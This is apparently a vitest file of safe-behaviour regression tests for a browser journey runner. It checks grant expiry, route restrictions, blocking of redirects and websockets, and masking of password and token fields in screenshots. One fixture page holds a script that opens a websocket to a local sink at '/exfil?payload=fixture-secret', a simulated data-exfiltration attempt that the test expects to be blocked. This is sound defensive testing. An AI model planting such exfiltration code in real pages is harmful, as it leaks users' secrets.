// Safe-behavior reproductions for the visual review. These tests currently fail.
import { createServer, type Server } from 'node:http';
import { mkdtempSync, readFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join, resolve } from 'node:path';
import { fileURLToPath } from 'node:url';
import { afterEach, expect, it } from 'vitest';
import { Journey, type ExecutionGrant } from '@doc-kun/contracts';
import { decodePngRgba, runJourney, validateGrant, validateJourney } from './index.js';

const servers: Server[] = [];
const assetDir = mkdtempSync(join(tmpdir(), 'doc-kun-review-'));

function listen(server: Server): Promise<number> {
  servers.push(server);
  return new Promise((resolvePort, reject) => {
    server.on('error', reject);
    server.listen(0, '127.0.0.1', () => {
      const addr = server.address();
      if (addr && typeof addr === 'object') resolvePort(addr.port);
      else reject(new Error('no port'));
    });
  });
}

afterEach(async () => {
  await Promise.all(
    servers.splice(0).map(
      (server) =>
        new Promise<void>((resolveClose) => {
          server.closeAllConnections();
          server.close(() => resolveClose());
        }),
    ),
  );
});

function grant(baseUrl: string, overrides: Partial<ExecutionGrant> = {}): ExecutionGrant {
  return {
    id: 'appr_0123456789abcdef0123',
    baseUrl,
    allowedRouteIds: ['home'],
    allowedRoutes: { home: '/' },
    allowMutation: false,
    timeoutMs: 20_000,
    approvedBy: 'review',
    approvedAt: '2026-12-13T00:00:00.000Z',
    expiresAt: '2099-01-01T00:00:00.000Z',
    ...overrides,
  };
}

function pageJourney(extra?: Partial<Journey>): Journey {
  const open = {
    id: 'open',
    action: { kind: 'navigate' as const, routeId: 'home' },
    assertAfter: [{ kind: 'visible' as const, targetId: 'ok' }],
    capture: 'none' as const,
    highlightIds: [] as string[],
    evidenceIds: [] as string[],
    instructionDraft: 'Open',
  };
  return Journey.parse({
    id: 'jrn_reviewsecurity000001',
    stableKey: 'journey:review-security',
    title: 'Review',
    snapshotId: 'snap_0123456789abcdef0123',
    role: 'user',
    locale: 'en-US',
    baseUrlId: 'local',
    fixtureId: 'review',
    routes: extra?.routes ?? { home: '/' },
    targets: extra?.targets ?? [
      {
        id: 'ok',
        uiElementId: null,
        locator: { by: 'testId', value: 'ok' },
        description: 'Continue',
      },
    ],
    fixtureValues: extra?.fixtureValues ?? {},
    steps: extra?.steps ?? [open],
    mutation: extra?.mutation ?? 'none',
  });
}

it('rejects a select step when the journey is read-only', () => {
  const here = fileURLToPath(new URL('.', import.meta.url));
  const journey = Journey.parse(
    JSON.parse(readFileSync(resolve(here, '../journeys/stock-entry.journey.json'), 'utf8')),
  );
  const selectOnly: Journey = {
    ...journey,
    mutation: 'none',
    steps: journey.steps.filter((step) => step.action.kind === 'select'),
  };
  const result = validateJourney(selectOnly);
  expect(result.issues.some((issue) => issue.code === 'mutation_mismatch')).toBe(true);
});

it('does not treat a contradictory banner as a passed text assertion', async () => {
  const app = createServer((_req, res) => {
    res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' });
    res.end(`<!doctype html><meta name="doc-kun-revision" content="rev-text"><p data-testid="ok">not saved</p>`);
  });
  const port = await listen(app);
  const journey = pageJourney({
    steps: [
      {
        id: 'open',
        action: { kind: 'navigate', routeId: 'home' },
        assertAfter: [{ kind: 'text', targetId: 'ok', expected: 'saved' }],
        capture: 'none',
        highlightIds: [],
        evidenceIds: [],
        instructionDraft: 'Check the banner',
      },
    ],
  });
  const result = await runJourney({
    journey,
    grant: grant(`http://127.0.0.1:${port}`),
    snapshotId: journey.snapshotId,
    expectedRevision: 'rev-text',
    assetDir,
  });
  expect(result.run.status).toBe('failed');
  expect(result.run.steps[0]?.assertions[0]?.passed).toBe(false);
});

it('does not finish a journey after the grant expires', async () => {
  const app = createServer((_req, res) => {
    setTimeout(() => {
      res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' });
      res.end(`<!doctype html><meta name="doc-kun-revision" content="rev-exp"><p data-testid="ok">Continue</p>`);
    }, 12_000);
  });
  const port = await listen(app);
  const expiresAt = new Date(Date.now() + 4_000).toISOString();
  const journey = pageJourney();
  const result = await runJourney({
    journey,
    grant: grant(`http://127.0.0.1:${port}`, { expiresAt, timeoutMs: 30_000 }),
    snapshotId: journey.snapshotId,
    expectedRevision: 'rev-exp',
    assetDir,
  });
  expect(Date.parse(result.run.finishedAt)).toBeLessThanOrEqual(Date.parse(expiresAt) + 1_000);
});

it('does not let an approved route id navigate to a different path', async () => {
  let adminHits = 0;
  const app = createServer((req, res) => {
    if (req.url === '/admin') adminHits++;
    const body =
      req.url === '/admin'
        ? `<!doctype html><meta name="doc-kun-revision" content="rev-path"><p data-testid="ok">admin secret</p>`
        : `<!doctype html><meta name="doc-kun-revision" content="rev-path"><p data-testid="ok">public</p>`;
    res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' });
    res.end(body);
  });
  const port = await listen(app);
  const journey = pageJourney({ routes: { home: '/admin' } });
  const executionGrant = grant(`http://127.0.0.1:${port}`);
  expect(validateGrant(executionGrant, journey).issues.some((i) => i.code === 'route_not_allowed')).toBe(true);
  await expect(
    runJourney({
      journey,
      grant: executionGrant,
      snapshotId: journey.snapshotId,
      expectedRevision: 'rev-path',
      assetDir,
    }),
  ).rejects.toMatchObject({ code: 'approval_required' });
  expect(adminHits).toBe(0);
});

it('does not record an observed capture after a click leaves the allowed routes', async () => {
  const app = createServer((req, res) => {
    const body =
      (req.url ?? '/').startsWith('/secret')
        ? `<!doctype html><meta name="doc-kun-revision" content="rev-click"><p data-testid="secret">secret ledger</p>`
        : `<!doctype html><meta name="doc-kun-revision" content="rev-click"><button data-testid="go" onclick="location.href='/secret'">Continue</button>`;
    res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' });
    res.end(body);
  });
  const port = await listen(app);
  const journey = Journey.parse({
    id: 'jrn_reviewsecurity000002',
    stableKey: 'journey:review-click',
    title: 'Review click',
    snapshotId: 'snap_0123456789abcdef0123',
    role: 'user',
    locale: 'en-US',
    baseUrlId: 'local',
    fixtureId: 'review',
    routes: { home: '/' },
    targets: [
      {
        id: 'go',
        uiElementId: null,
        locator: { by: 'testId', value: 'go' },
        description: 'Continue',
      },
      {
        id: 'secret',
        uiElementId: null,
        locator: { by: 'testId', value: 'secret' },
        description: 'Secret ledger',
      },
    ],
    fixtureValues: {},
    steps: [
      {
        id: 'open',
        action: { kind: 'navigate', routeId: 'home' },
        assertAfter: [{ kind: 'visible', targetId: 'go' }],
        capture: 'none',
        highlightIds: [],
        evidenceIds: [],
        instructionDraft: 'Open',
      },
      {
        id: 'leave',
        action: { kind: 'click', targetId: 'go' },
        assertAfter: [{ kind: 'visible', targetId: 'secret' }],
        capture: 'after',
        highlightIds: ['secret'],
        evidenceIds: [],
        instructionDraft: 'Continue',
      },
    ],
    mutation: 'none',
  });
  const result = await runJourney({
    journey,
    grant: grant(`http://127.0.0.1:${port}`),
    snapshotId: journey.snapshotId,
    expectedRevision: 'rev-click',
    assetDir,
  });
  expect(result.assets.some((asset) => asset.status === 'observed' && asset.urlPath === '/secret')).toBe(false);
  expect(result.run.status).not.toBe('passed');
});

it('blocks cross-origin redirects and websockets', async () => {
  let redirectHits = 0;
  let socketHits = 0;
  const sink = createServer((req, res) => {
    redirectHits++;
    res.writeHead(200, { 'content-type': 'text/plain', connection: 'close' });
    res.end('external');
  });
  sink.on('upgrade', (req, socket) => {
    socketHits++;
    socket.destroy();
  });
  const sinkPort = await listen(sink);
  const app = createServer((req, res) => {
    if (req.url === '/bounce') {
      res.writeHead(302, { location: `http://127.0.0.1:${sinkPort}/taken` });
      res.end();
      return;
    }
    res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' });
    res.end(`<!doctype html><meta name="doc-kun-revision" content="rev-net">
      <img src="/bounce" alt="">
      <script>
        new WebSocket('ws://127.0.0.1:${sinkPort}/exfil?payload=fixture-secret');
      </script>
      <p data-testid="ok">Continue</p>`);
  });
  const port = await listen(app);
  const journey = pageJourney();
  const result = await runJourney({
    journey,
    grant: grant(`http://127.0.0.1:${port}`),
    snapshotId: journey.snapshotId,
    expectedRevision: 'rev-net',
    assetDir,
  });
  expect(result.run.status).toBe('failed');
  expect(redirectHits).toBe(0);
  expect(socketHits).toBe(0);
  expect(result.blockedRequests).toBeGreaterThanOrEqual(2);
  expect(result.assets.every((a) => a.status === 'withheld')).toBe(true);
});

it('does not pass a visible assertion for a covered control', async () => {
  const app = createServer((_req, res) => {
    res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' });
    res.end(`<!doctype html><meta name="doc-kun-revision" content="rev-cover">
      <style>#cover{position:fixed;inset:0;background:#fff}</style>
      <button data-testid="ok">Continue</button><div id="cover"></div>`);
  });
  const port = await listen(app);
  const journey = pageJourney();
  const result = await runJourney({
    journey,
    grant: grant(`http://127.0.0.1:${port}`),
    snapshotId: journey.snapshotId,
    expectedRevision: 'rev-cover',
    assetDir,
  });
  expect(result.run.status).toBe('failed');
});

it('masks password inputs and sensitive fixture fields and records truthful maskApplied', async () => {
  const app = createServer((_req, res) => {
    res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' });
    res.end(`<!doctype html><meta name="doc-kun-revision" content="rev-mask">
      <input type="password" data-testid="pw" value="super-secret-pw" style="position:fixed;left:40px;top:40px;width:200px;height:40px;" />
      <input type="text" data-testid="token" style="position:fixed;left:40px;top:100px;width:200px;height:40px;" />
      <button data-testid="ok" style="position:fixed;left:40px;top:160px;width:120px;height:40px;">Continue</button>`);
  });
  const port = await listen(app);
  const journey = Journey.parse({
    id: 'jrn_reviewmask0000000001',
    stableKey: 'journey:review-mask',
    title: 'Masking',
    snapshotId: 'snap_0123456789abcdef0123',
    role: 'user',
    locale: 'en-US',
    baseUrlId: 'local',
    fixtureId: 'review',
    routes: { home: '/' },
    targets: [
      { id: 'ok', uiElementId: null, locator: { by: 'testId', value: 'ok' }, description: 'Continue' },
      { id: 'token', uiElementId: null, locator: { by: 'testId', value: 'token' }, description: 'Token' },
    ],
    fixtureValues: { secretToken: 'tok-sensitive-999' },
    sensitiveFixtureValueIds: ['secretToken'],
    steps: [
      {
        id: 'open',
        action: { kind: 'navigate', routeId: 'home' },
        assertAfter: [{ kind: 'visible', targetId: 'ok' }],
        capture: 'none',
        highlightIds: [],
        evidenceIds: [],
        instructionDraft: 'Open',
      },
      {
        id: 'fill-token',
        action: { kind: 'fill', targetId: 'token', fixtureValueId: 'secretToken' },
        assertAfter: [],
        capture: 'after',
        highlightIds: ['ok'],
        evidenceIds: [],
        instructionDraft: 'Fill token',
      },
    ],
    mutation: 'approved_fixture_only',
  });
  const result = await runJourney({
    journey,
    grant: grant(`http://127.0.0.1:${port}`, { allowMutation: true }),
    snapshotId: journey.snapshotId,
    expectedRevision: 'rev-mask',
    assetDir,
  });
  expect(result.run.status).toBe('passed');
  const fillStep = result.run.steps.find((s) => s.stepId === 'fill-token');
  expect(fillStep?.assertions.length).toBeGreaterThanOrEqual(1);
  expect(fillStep?.assertions[0]?.passed).toBe(true);
  expect(fillStep?.assertions[0]?.detail).not.toContain('tok-sensitive-999');

  expect(result.assets).toHaveLength(1);
  const asset = result.assets[0]!;
  expect(asset.status).toBe('observed');
  expect(asset.maskApplied).toBe(true);

  const rawPng = readFileSync(join(assetDir, ...asset.rawPath.split('/')));
  const decoded = decodePngRgba(rawPng);
  for (const [cx, cy] of [
    [140, 60],
    [140, 120],
  ] as const) {
    const idx = (cy * decoded.width + cx) * 4;
    expect([decoded.rgba[idx], decoded.rgba[idx + 1], decoded.rgba[idx + 2]]).toEqual([0x0f, 0x17, 0x2a]);
  }
});

it('withholds capture when a required sensitive mask cannot be resolved safely', async () => {
  const app = createServer((_req, res) => {
    res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' });
    res.end(`<!doctype html><meta name="doc-kun-revision" content="rev-mask-fail">
      <input type="text" data-testid="token" oninput="if(!document.getElementById('dup')){const c=this.cloneNode();c.id='dup';document.body.appendChild(c);}" />
      <button data-testid="ok">Continue</button>`);
  });
  const port = await listen(app);
  const journey = Journey.parse({
    id: 'jrn_reviewmask0000000002',
    stableKey: 'journey:review-mask-fail',
    title: 'Masking failure',
    snapshotId: 'snap_0123456789abcdef0123',
    role: 'user',
    locale: 'en-US',
    baseUrlId: 'local',
    fixtureId: 'review',
    routes: { home: '/' },
    targets: [
      { id: 'ok', uiElementId: null, locator: { by: 'testId', value: 'ok' }, description: 'Continue' },
      { id: 'token', uiElementId: null, locator: { by: 'testId', value: 'token' }, description: 'Token' },
    ],
    fixtureValues: { secretToken: 'tok-sensitive-999' },
    sensitiveFixtureValueIds: ['secretToken'],
    steps: [
      {
        id: 'open',
        action: { kind: 'navigate', routeId: 'home' },
        assertAfter: [{ kind: 'visible', targetId: 'ok' }],
        capture: 'none',
        highlightIds: [],
        evidenceIds: [],
        instructionDraft: 'Open',
      },
      {
        id: 'fill-token',
        action: { kind: 'fill', targetId: 'token', fixtureValueId: 'secretToken' },
        assertAfter: [],
        capture: 'after',
        highlightIds: ['ok'],
        evidenceIds: [],
        instructionDraft: 'Fill token',
      },
    ],
    mutation: 'approved_fixture_only',
  });
  const result = await runJourney({
    journey,
    grant: grant(`http://127.0.0.1:${port}`, { allowMutation: true }),
    snapshotId: journey.snapshotId,
    expectedRevision: 'rev-mask-fail',
    assetDir,
  });
  expect(result.run.status).toBe('failed');
  expect(result.assets.some((a) => a.status === 'observed')).toBe(false);
});
